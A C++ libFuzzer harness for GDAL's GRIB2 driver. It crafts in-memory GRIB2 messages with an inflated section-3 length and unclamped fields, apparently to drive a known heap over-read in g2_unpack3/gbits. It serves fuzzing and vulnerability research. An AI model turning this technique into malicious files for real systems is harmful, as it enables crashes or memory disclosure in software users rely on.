#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_error.h"
#include "cpl_vsi.h"

// This harness opens a NEW ROUTE into the GRIB2 unpack region through the
// section-3 (Grid Definition Template) parse path (H5: g2_unpack3 -> gbits),
// rather than the section-7 simple-packing data path the original PoC walked.
//
// We build a GRIB2 container in-memory: fixed "GRIB" magic, edition 2, a valid
// enough section 0/1, and then a section 3 whose declared grid definition
// template demands more octets than the message actually provides.  The fields
// that control the g2_unpack3 / gbits over-read (grid template number, number
// of data points, number of octets per template entry, section 3 length) are
// carved straight from the fuzz bytes and left unclamped, so libFuzzer can
// drive gbits past the end of the message buffer through this earlier parse
// step.  The whole message is then handed to the public GDAL open API exactly
// the way the reference harness hands raw bytes to GDAL (via an in-memory
// VSI file), so the recorded PoC remains a valid seed.

static void put_u32(unsigned char *p, uint32_t v)
{
    p[0] = (unsigned char)((v >> 24) & 0xFF);
    p[1] = (unsigned char)((v >> 16) & 0xFF);
    p[2] = (unsigned char)((v >> 8) & 0xFF);
    p[3] = (unsigned char)(v & 0xFF);
}

static void put_u16(unsigned char *p, uint16_t v)
{
    p[0] = (unsigned char)((v >> 8) & 0xFF);
    p[1] = (unsigned char)(v & 0xFF);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    // One-time library init.
    static bool initialized = false;
    if (!initialized)
    {
        GDALAllRegister();
        CPLSetConfigOption("CPL_TMPDIR", "/tmp");
        initialized = true;
    }

    // Carve the controlling fields from the first bytes of the fuzz input.
    // Need at least a few bytes to steer; otherwise just feed raw bytes through.
    const char *pszFilename = "/vsimem/grib_h5_test";

    // If the input already looks like a GRIB message (starts with "GRIB"),
    // pass it through unmodified so the recorded PoC remains a valid seed and
    // the fuzzer can mutate it freely.
    bool passthrough = (size >= 4 && data[0] == 'G' && data[1] == 'R' &&
                        data[2] == 'I' && data[3] == 'B');

    unsigned char *msg = nullptr;
    size_t msgLen = 0;

    if (passthrough)
    {
        msg = (unsigned char *)CPLMalloc(size ? size : 1);
        memcpy(msg, data, size);
        msgLen = size;
    }
    else
    {
        if (size < 8)
            return 0;

        // Controlling values carved from the fuzz bytes (unclamped).
        uint16_t gridTmplNum = (uint16_t)((data[0] << 8) | data[1]); // sect3 template number
        uint32_t ndpts = (uint32_t)((data[2] << 24) | (data[3] << 16) |
                                    (data[4] << 8) | data[5]);       // number of data points
        uint8_t numOctets = data[6]; // octets per optional list entry
        uint8_t interp = data[7];    // interpretation of list

        // The remaining bytes become the (deliberately short) template payload
        // for section 3.  We intentionally advertise a section-3 length that
        // may exceed the bytes actually present, so g2_unpack3's gbits call
        // walks off the end of the message buffer.
        const uint8_t *tmplPayload = data + 8;
        size_t tmplPayloadLen = size - 8;

        // ---- Build the GRIB2 message ----
        // Section 0 (16 bytes): "GRIB" + reserved + discipline + edition + total length
        // Section 1 (variable): identification
        // Section 3 (variable): grid definition (the target of this harness)
        // Section 8 "7777" end marker.

        // Fixed-size sub-pieces.
        // Section 0
        const size_t sect0Len = 16;
        // Section 1: minimal identification section, length 21.
        const size_t sect1Len = 21;
        // Section 3 header occupies 14 bytes before the GDT values:
        //   4 (len) + 1 (secnum=3) + 1 (source) + 4 (ndpts) + 1 (numOctets) +
        //   1 (interp) + 2 (gdt number)
        const size_t sect3Header = 14;

        // Declared section-3 length: we make it large enough to force g2_unpack3
        // to read template octets that may run past the end of the buffer.
        // Derive a nominal template size from ndpts (small) so we stay fast but
        // can still exceed the actual payload.
        size_t declaredTmplBytes = tmplPayloadLen;
        // Advertise an inflated section-3 length so the parser trusts more
        // octets than exist.
        uint32_t sect3DeclaredLen = (uint32_t)(sect3Header + declaredTmplBytes + 64);

        // Section 8
        const size_t sect8Len = 4;

        size_t sect3ActualLen = sect3Header + tmplPayloadLen;

        msgLen = sect0Len + sect1Len + sect3ActualLen + sect8Len;
        if (msgLen > (size_t)64 * 1024)
            return 0; // keep per-input work small

        msg = (unsigned char *)CPLMalloc(msgLen);
        memset(msg, 0, msgLen);

        size_t off = 0;

        // --- Section 0 ---
        msg[off + 0] = 'G';
        msg[off + 1] = 'R';
        msg[off + 2] = 'I';
        msg[off + 3] = 'B';
        msg[off + 4] = 0;  // reserved
        msg[off + 5] = 0;  // reserved
        msg[off + 6] = 0;  // discipline
        msg[off + 7] = 2;  // edition 2
        // total length (8-byte big-endian): high 4 bytes zero.
        put_u32(msg + off + 8, 0);
        put_u32(msg + off + 12, (uint32_t)msgLen);
        off += sect0Len;

        // --- Section 1 (identification), length 21, section number 1 ---
        put_u32(msg + off + 0, (uint32_t)sect1Len);
        msg[off + 4] = 1; // section number
        put_u16(msg + off + 5, 0);   // originating centre
        put_u16(msg + off + 7, 0);   // sub-centre
        msg[off + 9] = 2;            // master tables version
        msg[off + 10] = 0;           // local tables version
        msg[off + 11] = 0;           // significance of ref time
        put_u16(msg + off + 12, 2020); // year
        msg[off + 14] = 1;           // month
        msg[off + 15] = 1;           // day
        msg[off + 16] = 0;           // hour
        msg[off + 17] = 0;           // minute
        msg[off + 18] = 0;           // second
        msg[off + 19] = 0;           // production status
        msg[off + 20] = 1;           // type of data
        off += sect1Len;

        // --- Section 3 (grid definition) ---
        // Use the INFLATED declared length so the parser over-trusts.
        put_u32(msg + off + 0, sect3DeclaredLen);
        msg[off + 4] = 3;            // section number
        msg[off + 5] = 0;            // source of grid definition
        put_u32(msg + off + 6, ndpts);   // number of data points (unclamped)
        msg[off + 10] = numOctets;       // number of octets for optional list
        msg[off + 11] = interp;          // interpretation of list
        put_u16(msg + off + 12, gridTmplNum); // grid definition template number
        // Splice the (short) template payload immediately after the header.
        if (tmplPayloadLen > 0)
            memcpy(msg + off + sect3Header, tmplPayload, tmplPayloadLen);
        off += sect3ActualLen;

        // --- Section 8 (end marker "7777") ---
        msg[off + 0] = '7';
        msg[off + 1] = '7';
        msg[off + 2] = '7';
        msg[off + 3] = '7';
        off += sect8Len;
    }

    // Install the in-memory message as a VSI file (library does not own msg;
    // FALSE => do not take ownership, we free it ourselves after close).
    VSILFILE *fp = VSIFileFromMemBuffer(
        pszFilename, reinterpret_cast<GByte *>(msg), msgLen, FALSE);
    if (fp)
        VSIFCloseL(fp);

    CPLPushErrorHandler(CPLQuietErrorHandler);

    // Drive the GRIB driver's public open path, which routes into
    // GRIBDataset::Open -> ReadGribData -> ReadGrib2Record -> unpk_g2ncep ->
    // g2_getfld -> g2_unpack3 -> gbits for our crafted section 3.
    const char *const apszDrivers[] = { "GRIB", nullptr };
    GDALDatasetH hDS = GDALOpenEx(
        pszFilename, GDAL_OF_RASTER | GDAL_OF_READONLY,
        apszDrivers, nullptr, nullptr);

    if (hDS)
    {
        // Touch the raster bands to force LoadData / data unpack as well.
        int nBands = GDALGetRasterCount(hDS);
        for (int b = 1; b <= nBands && b <= 4; ++b)
        {
            GDALRasterBandH hBand = GDALGetRasterBand(hDS, b);
            if (hBand == nullptr)
                continue;
            int nXSize = GDALGetRasterBandXSize(hBand);
            int nYSize = GDALGetRasterBandYSize(hBand);
            if (nXSize > 0 && nYSize > 0 &&
                (int64_t)nXSize * nYSize < 1000000)
            {
                double *buf = (double *)VSIMalloc(
                    (size_t)nXSize * nYSize * sizeof(double));
                if (buf)
                {
                    GDALRasterIO(hBand, GF_Read, 0, 0, nXSize, nYSize,
                                 buf, nXSize, nYSize, GDT_Float64, 0, 0);
                    VSIFree(buf);
                }
            }
        }
        GDALClose(hDS);
    }

    CPLPopErrorHandler();

    VSIUnlink(pszFilename);
    CPLFree(msg);

    return 0;
}